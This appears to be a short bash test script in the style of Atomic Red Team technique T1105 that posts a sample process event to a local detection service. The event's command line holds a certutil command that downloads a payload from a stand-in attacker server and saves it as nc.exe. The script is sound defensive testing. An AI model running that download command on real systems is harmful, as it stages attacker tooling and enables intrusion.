#!/bin/bash
# Atomic Red Team Test - T1105 (Ingress Tool Transfer / Certutil Download)
echo "[+] Executing T1105 - Certutil Binary File Download"
curl -s -X POST "http://localhost:8080/predict" \
  -H "Content-Type: application/json" \
  -d '{
    "user": "service_account",
    "command_line": "certutil.exe -urlcache -split -f http://evil-c2-server.com/payload.exe C:\\Temp\\nc.exe",
    "process_name": "certutil.exe",
    "parent_process_name": "cmd.exe",
    "bytes_out": 5000000
  }'
